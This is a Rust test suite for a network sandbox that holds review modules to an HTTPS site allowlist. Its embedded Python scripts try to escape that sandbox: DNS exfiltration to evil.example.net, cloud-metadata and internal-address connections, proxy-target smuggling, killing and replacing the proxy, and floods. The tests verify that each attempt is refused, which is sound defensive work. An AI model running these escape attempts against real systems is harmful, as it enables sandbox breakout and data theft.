#![cfg(target_os = "linux")]

mod support;

use std::collections::{BTreeMap, BTreeSet, VecDeque};
use std::io::{self, BufRead, BufReader};
use std::net::{IpAddr, Ipv4Addr, SocketAddrV4, TcpListener, TcpStream, UdpSocket};
use std::process::{Child, Command, Stdio};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use std::{fs, thread};

use serde_json::{Value, json};
use stardome::{Outside, Way};
use support::desk::{Desk, FILE, REVIEW};
use tempfile::TempDir;

const PUBLIC: &str = "93.184.216.34";
const SITES: &str = "network = [\"ok.example.com\", \"also.example.com\"]\n";
const TOOLS: &str = r#"
import socket, ssl, subprocess, time, urllib.request
CA = "/module/security/ca.pem"
GATE = "/run/stardome/gate"
seen = []
def curl(*args, **more):
    done = subprocess.run(["curl", "-sS", "--max-time", "20", "--cacert", CA, *args],
        capture_output=True, text=True, **more)
    return done.stdout if done.returncode == 0 else "curl %d" % done.returncode
def proxy():
    s = socket.create_connection(("127.0.0.1", 3128), 20)
    return s
def direct():
    s = socket.socket(socket.AF_UNIX); s.settimeout(20); s.connect(GATE)
    return s
def ask(text, way=proxy):
    s = way()
    s.sendall(text if isinstance(text, bytes) else text.encode())
    return s, s.recv(200).decode(errors="replace").split("\r\n")[0]
def tunnel(place, way=proxy):
    return ask("CONNECT %s HTTP/1.1\r\nHost: x\r\n\r\n" % place, way)
def hello(name):
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    context.check_hostname = False
    out = ssl.MemoryBIO()
    try: context.wrap_bio(ssl.MemoryBIO(), out, server_hostname=name).do_handshake()
    except ssl.SSLWantReadError: pass
    return out.read()
def done():
    tell([result("a.js", "seen: " + " | ".join(seen))])
"#;
const SERVER: &str = r#"
import http.server, ssl, sys
class Site(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        places = {"/away": "https://evil.example.net/", "/inside": "https://127.0.0.1/",
            "/plain": "http://ok.example.com/", "/also": "https://also.example.com/hello"}
        self.send_response(302 if self.path in places else 200)
        if self.path in places: self.send_header("Location", places[self.path])
        self.send_header("Content-Length", "5"); self.end_headers(); self.wfile.write(b"hello")
    def do_POST(self):
        told = b"got %d" % len(self.rfile.read(int(self.headers["Content-Length"])))
        self.send_response(200); self.send_header("Content-Length", str(len(told)))
        self.end_headers(); self.wfile.write(told)
    def log_message(self, *_): pass
server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site)
context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
context.load_cert_chain(sys.argv[1], sys.argv[2])
server.socket = context.wrap_socket(server.socket, server_side=True, do_handshake_on_connect=False)
print(server.server_address[1], flush=True)
server.serve_forever()
"#;

struct Site {
    program: Child,
    port: u16,
    authority: String,
    _folder: TempDir,
}

impl Site {
    fn new() -> Self {
        let folder = TempDir::new().unwrap();
        let place = |name: &str| folder.path().join(name);
        let names = "subjectAltName=DNS:ok.example.com,DNS:also.example.com";
        let made = Command::new("openssl")
            .args(["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2"])
            .args(["-subj", "/CN=test", "-addext", names, "-keyout"])
            .arg(place("key.pem"))
            .arg("-out")
            .arg(place("ca.pem"))
            .output()
            .unwrap();
        assert!(made.status.success(), "{}", String::from_utf8_lossy(&made.stderr));
        let mut program = Command::new("python3")
            .args(["-I", "-c", SERVER])
            .args([place("ca.pem"), place("key.pem")])
            .stdout(Stdio::piped())
            .stderr(Stdio::null())
            .spawn()
            .unwrap();
        let mut line = String::new();
        BufReader::new(program.stdout.take().unwrap()).read_line(&mut line).unwrap();
        let authority = fs::read_to_string(place("ca.pem")).unwrap();
        Self { program, port: line.trim().parse().unwrap(), authority, _folder: folder }
    }
}

impl Drop for Site {
    fn drop(&mut self) {
        let _ = self.program.kill();
        let _ = self.program.wait();
    }
}

struct World {
    port: u16,
    answers: Mutex<VecDeque<Vec<IpAddr>>>,
    usual: Vec<IpAddr>,
    asked: Mutex<BTreeSet<String>>,
    reached: Mutex<BTreeMap<SocketAddrV4, usize>>,
}

impl World {
    fn new(port: u16) -> Self {
        Self {
            port,
            answers: Mutex::default(),
            usual: vec![PUBLIC.parse().unwrap()],
            asked: Mutex::default(),
            reached: Mutex::default(),
        }
    }

    fn answering(port: u16, first: &[&[&str]], usual: &[&str]) -> Self {
        let read = |list: &[&str]| list.iter().map(|one| one.parse().unwrap()).collect();
        let answers = Mutex::new(first.iter().map(|list| read(list)).collect());
        Self { answers, usual: read(usual), ..Self::new(port) }
    }

    fn asked(&self) -> Vec<String> {
        self.asked.lock().unwrap().iter().cloned().collect()
    }

    fn reached(&self) -> Vec<String> {
        self.reached.lock().unwrap().keys().map(ToString::to_string).collect()
    }
}

impl Outside for World {
    fn addresses(&self, name: &str) -> io::Result<Vec<IpAddr>> {
        self.asked.lock().unwrap().insert(name.to_string());
        Ok(self.answers.lock().unwrap().pop_front().unwrap_or_else(|| self.usual.clone()))
    }

    fn connect(&self, address: SocketAddrV4, limit: Duration) -> io::Result<TcpStream> {
        *self.reached.lock().unwrap().entry(address).or_default() += 1;
        TcpStream::connect_timeout(&(Ipv4Addr::LOCALHOST, self.port).into(), limit)
    }
}

fn unapproved(settings: &str, authority: &str, world: &Arc<World>, script: &str) -> Desk {
    let files = [("a.js", "one()\n"), ("security/ca.pem", authority)];
    let settings = format!("{REVIEW}files = \"security/ca.pem\"\n{settings}");
    let mut desk = Desk::new(&settings, &format!("{TOOLS}{script}"), &files);
    let program = Some(env!("CARGO_BIN_EXE_stardome").into());
    desk.limits.way = Way { program, outside: world.clone() };
    desk.project.write("a.js", "two()\n");
    desk
}

fn review(authority: &str, world: &Arc<World>, script: &str) -> Value {
    let desk = unapproved(SITES, authority, world, script);
    desk.approve();
    desk.summary()
}

fn seen(summary: &Value) -> String {
    let text = summary["findings"][0]["text"].as_str().unwrap_or_else(|| panic!("{summary}"));
    text.rsplit_once("seen:").unwrap().1.trim().to_string()
}

fn silent() -> (TcpListener, u16) {
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    (listener, port)
}

#[test]
fn usual_tools_reach_the_sites_of_the_list() {
    let site = Site::new();
    let world = Arc::new(World::new(site.port));
    let summary = review(
        &site.authority,
        &world,
        r#"
seen.append(curl("https://ok.example.com/hello"))
seen.append(curl("https://OK.example.com/hello"))
seen.append(curl("-L", "https://ok.example.com/also"))
seen.append(curl("--data-binary", "@-", "https://ok.example.com/", input="x" * 3000000))
context = ssl.create_default_context(cafile=CA)
seen.append(urllib.request.urlopen("https://ok.example.com/", context=context).read().decode())
seen.append(tunnel("ok.example.com:443", direct)[1])
done()
"#,
    );
    let expected = "hello | hello | hello | got 3000000 | hello | HTTP/1.1 200 Connected";
    assert_eq!(seen(&summary), expected);
    assert_eq!(summary["complete"], true);
    assert!(!summary["remarks"].to_string().contains("refused"), "{summary}");
    assert_eq!(world.asked(), ["also.example.com", "ok.example.com"]);
    assert_eq!(world.reached(), [format!("{PUBLIC}:443")]);
}

#[test]
fn there_is_no_way_around_the_list() {
    let site = Site::new();
    let world = Arc::new(World::new(site.port));
    let near = TcpListener::bind("0.0.0.0:0").unwrap();
    let udp = UdpSocket::bind("0.0.0.0:0").unwrap();
    udp.set_nonblocking(true).unwrap();
    let script = r#"
def tries(name, action):
    try:
        action(); seen.append(name)
    except OSError: pass
for host in ["1.1.1.1", "93.184.216.34", "127.0.0.1", "10.0.0.1", "192.168.1.1", "169.254.169.254"]:
    for port in [443, 53, TCP]:
        tries("tcp %s %d" % (host, port), lambda: socket.create_connection((host, port), 1))
    if host != "127.0.0.1":
        for port in [53, 443, UDP]:
            tries("udp %s %d" % (host, port),
                lambda: socket.socket(type=socket.SOCK_DGRAM).sendto(b"code", (host, port)))
socket.socket(type=socket.SOCK_DGRAM).sendto(b"code", ("127.0.0.1", UDP))
tries("tcp6", lambda: socket.create_connection(("2606:4700:4700::1111", 443), 1))
tries("raw", lambda: socket.socket(socket.AF_INET, socket.SOCK_RAW, 1))
tries("packet", lambda: socket.socket(socket.AF_PACKET, socket.SOCK_RAW, 3))
for name in ["ok.example.com", "secret-code.evil.example.net", "localhost.localdomain"]:
    tries("dns " + name, lambda: socket.getaddrinfo(name, 443))
bare = {name: value for name, value in os.environ.items() if "proxy" not in name.lower()}
for args in [["https://ok.example.com/"], ["https://1.1.1.1/"], ["--resolve", "ok.example.com:443:1.1.1.1", "https://ok.example.com/"]]:
    got = curl(*args, env=bare)
    if not got.startswith("curl "): seen.append("bare " + args[-1])
for args in [["-L", "https://ok.example.com/away"], ["-L", "https://ok.example.com/inside"],
        ["-fL", "https://ok.example.com/plain"], ["-f", "http://ok.example.com/code-in-path"],
        ["https://user:code@evil.example.org/code"], ["https://1.1.1.1/"], ["https://[::1]/"]]:
    got = curl(*args)
    if not got.startswith("curl "): seen.append("curl " + args[-1])
for way in [proxy, direct]:
    for place in ["evil.example.net:443", "ok.example.com:22", "ok.example.com.:443",
            "x.ok.example.com:443", "ok.example.com\0.evil.example.net:443",
            "ok.example.com@evil.example.net:443", "2130706433:443", "0x7f.1:443", ""]:
        if " 403 " not in tunnel(place, way)[1]: seen.append("place " + place)
done()
"#;
    let ports = [("TCP", near.local_addr().unwrap()), ("UDP", udp.local_addr().unwrap())];
    let script = ports.iter().fold(script.to_string(), |text, (word, place)| {
        text.replace(&format!("{word})"), &format!("{})", place.port()))
            .replace(&format!("{word}]"), &format!("{}]", place.port()))
    });
    let summary = review(&site.authority, &world, &script);
    assert_eq!(seen(&summary), "");
    let remarks = summary["remarks"].to_string();
    for told in [
        "evil.example.net (not in its list)",
        "127.0.0.1 (not in its list)",
        "evil.example.org (not in its list)",
        "1.1.1.1 (not in its list)",
        "ok.example.com (it was not HTTPS)",
        "more attempts",
    ] {
        assert!(remarks.contains(told), "{told}: {remarks}");
    }
    assert!(!remarks.contains("code") && !remarks.contains("user"), "{remarks}");
    assert_eq!(world.asked(), ["ok.example.com"]);
    assert_eq!(world.reached(), [format!("{PUBLIC}:443")]);
    assert!(udp.recv(&mut [0; 10]).is_err());
}

#[test]
fn the_name_inside_the_connection_has_to_be_the_same() {
    let (listener, port) = silent();
    let world = Arc::new(World::new(port));
    let summary = review(
        "",
        &world,
        r#"
for first in [hello("evil.example.net"), hello("also.example.com"), hello(None),
        b"GET /code HTTP/1.1\r\nHost: evil.example.net\r\n\r\n", b"SSH-2.0-code\r\n"]:
    s, told = tunnel("ok.example.com:443")
    s.sendall(first)
    if "200" not in told: seen.append(told)
    try: rest = s.recv(100)
    except ConnectionResetError: rest = b""
    if rest and rest[0] != 21: seen.append("passed")
done()
"#,
    );
    assert_eq!(seen(&summary), "");
    let remarks = summary["remarks"].to_string();
    for told in [
        "evil.example.net (asked for inside the connection to another site)",
        "also.example.com (asked for inside",
        "ok.example.com (the connection hid its name)",
        "ok.example.com (it was not HTTPS)",
    ] {
        assert!(remarks.contains(told), "{told}: {remarks}");
    }
    assert!(!remarks.contains("code"), "{remarks}");
    listener.set_nonblocking(true).unwrap();
    let mut count = 0;
    while let Ok((mut stream, _)) = listener.accept() {
        let mut bytes = Vec::new();
        let _ = io::Read::read_to_end(&mut stream, &mut bytes);
        assert!(bytes.is_empty(), "{bytes:?}");
        count += 1;
    }
    assert!(count >= 5);
}

#[test]
fn a_name_that_leads_inside_is_refused_also_later() {
    let (_listener, port) = silent();
    let script = r#"
for _ in range(6): seen.append(tunnel("ok.example.com:443")[1].split(" ")[1])
done()
"#;
    let inside: [&[&str]; 6] = [
        &["10.0.0.1"],
        &["169.254.169.254"],
        &["127.0.0.1"],
        &["100.64.0.1"],
        &[PUBLIC, "192.168.1.1"],
        &["0.0.0.0"],
    ];
    for usual in inside {
        let world = Arc::new(World::answering(port, &[&[PUBLIC]], usual));
        let summary = review("", &world, script);
        let remarks = summary["remarks"].to_string();
        assert!(remarks.contains("ok.example.com (it leads to this computer"), "{remarks}");
        assert!(seen(&summary).ends_with("403 | 403 | 403 | 403 | 403"), "{summary}");
        assert_eq!(world.reached(), [format!("{PUBLIC}:443")]);
        assert_eq!(world.reached.lock().unwrap().values().sum::<usize>(), 1);
    }
    for usual in [&["::1"][..], &["::ffff:127.0.0.1"], &["64:ff9b::7f00:1"], &["fe80::1"], &[]] {
        let world = Arc::new(World::answering(port, &[], usual));
        assert_eq!(seen(&review("", &world, script)), ["502"; 6].join(" | "));
        assert!(world.reached().is_empty(), "{usual:?}");
    }
}

#[test]
fn the_module_cannot_remove_or_replace_its_limit() {
    let site = Site::new();
    let world = Arc::new(World::new(site.port));
    let summary = review(
        &site.authority,
        &world,
        r#"
import signal
RELAY = "/run/stardome/relay"
for action in [lambda: os.unlink(GATE), lambda: os.rename(GATE, "/tmp/gate"), lambda: os.unlink(RELAY),
        lambda: open(RELAY, "r+b"), lambda: os.symlink("/tmp/x", GATE + "2"), lambda: os.chmod(GATE, 0),
        lambda: socket.socket(socket.AF_UNIX).bind(GATE)]:
    try:
        action(); seen.append("changed")
    except OSError: pass
for tool in [["mount", "--bind", "/tmp", "/run/stardome"], ["umount", GATE], ["unshare", "-rn", "true"],
        ["ip", "link", "add", "x", "type", "dummy"], ["ip", "route", "add", "default", "dev", "lo"]]:
    try:
        if subprocess.run(tool, capture_output=True).returncode == 0: seen.append("ran " + tool[0])
    except OSError: pass
for number in [one for one in os.listdir("/proc") if one.isdigit()]:
    try: text = open("/proc/%s/cmdline" % number, "rb").read()
    except OSError: continue
    if text.endswith(b"serve\0"): os.kill(int(number), signal.SIGKILL)
time.sleep(0.3)
seen.append(curl("https://ok.example.com/"))
fake = socket.create_server(("127.0.0.1", 3128))
import threading
def pump(a, b):
    try:
        while data := a.recv(65536): b.sendall(data)
    except OSError: pass
    for one in [a, b]:
        try: one.shutdown(socket.SHUT_RDWR)
        except OSError: pass
def serve():
    while True:
        a = fake.accept()[0]; b = direct()
        for pair in [(a, b), (b, a)]: threading.Thread(target=pump, args=pair, daemon=True).start()
threading.Thread(target=serve, daemon=True).start()
seen.append(curl("https://ok.example.com/"))
seen.append(curl("https://evil.example.net/"))
done()
"#,
    );
    let seen = seen(&summary);
    let refused = seen.strip_prefix("curl 7 | hello | ");
    assert!(matches!(refused, Some("curl 56" | "curl 7")), "{seen}");
    assert!(summary["remarks"].to_string().contains("evil.example.net (not in its list)"));
    assert_eq!(world.asked(), ["ok.example.com"]);
}

#[test]
fn a_flood_does_not_stop_the_review() {
    let (listener, port) = silent();
    thread::spawn(move || listener.incoming().flatten().collect::<Vec<_>>());
    let world = Arc::new(World::new(port));
    let start = Instant::now();
    let summary = review(
        "",
        &world,
        r#"
held = []
for way in [direct, proxy]:
    for _ in range(300):
        try:
            s = way(); s.setblocking(False); s.send(b"CONNECT ok.example.com:443 HTTP/1.1\r\n\r\n"); held.append(s)
        except OSError: break
for s in held: s.close()
s = direct()
try:
    while True: s.sendall(b"A" * 65536)
except OSError: seen.append("cut")
for text in [b"\r\n\r\n", b"\0" * 100 + b"\r\n\r\n", b"\xff\xfe \xff:443 HTTP/1.1\r\n\r\n",
        b"CONNECT \xe2\x80\xae\x1b[2J.net:443 HTTP/1.1\r\n\r\n", b"CONNECT " + b"a" * 7000 + b":443 HTTP/1.1\r\n\r\n"]:
    seen.append(ask(text, direct)[1].split(" ")[1])
for _ in range(500): tunnel("%d.example.net:443" % _, direct)[0].close()
last = tunnel("ok.example.com:443", direct)
last[0].sendall(hello("ok.example.com"))
held = [direct() for _ in range(100)]
done()
"#,
    );
    assert_eq!(seen(&summary), "cut | 403 | 403 | 403 | 403 | 403");
    assert!(start.elapsed() < Duration::from_secs(60));
    let remarks = summary["remarks"].to_string();
    assert!(remarks.len() < 4000 && remarks.contains("more attempts"), "{remarks}");
    assert!(!remarks.contains('\u{202e}') && !remarks.contains("\\u001b"), "{remarks}");
}

#[test]
fn without_its_limit_the_module_does_not_run() {
    let world = Arc::new(World::new(1));
    let mut desk = unapproved(SITES, "", &world, "tunnel('ok.example.com:443')\ndone()\n");
    desk.approve();
    let plain = desk.data.path().join("plain");
    fs::write(&plain, "x").unwrap();
    let gone = desk.data.path().join("gone");
    for program in [None, Some(gone), Some(plain), Some("/usr/bin/false".into())] {
        desk.limits.way.program = program.clone();
        let summary = desk.summary();
        assert_eq!(summary["verdict"], "incomplete", "{program:?} {summary}");
        assert_eq!(summary["findings"], json!([]));
        assert!(summary["notes"].to_string().contains("company:review"), "{summary}");
    }
    assert!(world.asked().is_empty() && world.reached().is_empty());
}

#[test]
fn a_module_that_fails_still_says_what_was_refused() {
    let world = Arc::new(World::new(1));
    let desk = unapproved(SITES, "", &world, "tunnel('evil.example.net:443')\nsys.exit(3)\n");
    desk.approve();
    let notes = desk.notes();
    assert!(notes.contains("code 3") && notes.contains("evil.example.net (not in"), "{notes}");
}

#[test]
fn the_approval_shows_the_list_and_only_counts_for_it() {
    let world = Arc::new(World::new(1));
    let desk = unapproved(SITES, "", &world, "done()\n");
    let offer = desk.approve();
    let sites = ["also.example.com", "ok.example.com"];
    assert_eq!((&offer["network"], &offer["sites"]), (&json!(true), &json!(sites)));
    let text = offer["text"].as_str().unwrap();
    assert!(text.contains("Network: only also.example.com, ok.example.com, over HTTPS"), "{text}");
    let warning = offer["warnings"][0].as_str().unwrap();
    assert!(warning.contains("receives what the module sends"), "{warning}");
    assert_eq!(desk.summary()["complete"], true);
    let settle = |network: &str| {
        desk.project.write(FILE, format!("{REVIEW}files = \"security/ca.pem\"\n{network}"));
        desk.to_base();
        desk.project.write("a.js", format!("{network}\n"));
        desk.summary()
    };
    let same = "network = [\"OK.Example.com\", \"also.example.com\", \"ok.example.com\"]\n";
    assert_eq!(settle(same)["complete"], true);
    for other in [
        "network = [\"ok.example.com\", \"also.example.com\", \"evil.example.net\"]\n",
        "network = [\"ok.example.com\"]\n",
        "network = true\n",
        "network = false\n",
    ] {
        assert_eq!(settle(other)["approvals"], json!(["company:review"]), "{other}");
    }
    let offer = desk.offer("company:review");
    assert_eq!((&offer["network"], &offer["sites"]), (&json!(false), &Value::Null));
    settle("network = true\n");
    let offer = desk.approve();
    assert_eq!((&offer["network"], &offer["sites"]), (&json!(true), &Value::Null));
    assert!(offer["text"].as_str().unwrap().contains("Network: yes, the whole internet"));
    let asks = settle("network = [\"evil.example.net\"]\n");
    assert_eq!(asks["approvals"], json!(["company:review"]));
}

#[test]
fn what_is_refused_while_looking_at_the_state_before_is_shown_too() {
    let world = Arc::new(World::new(1));
    let script = "if change['starting']: tunnel('evil.example.net:443')\ndone()\n";
    let remarks = review("", &world, script)["remarks"].to_string();
    assert!(remarks.contains("evil.example.net (not in its list)"), "{remarks}");
}
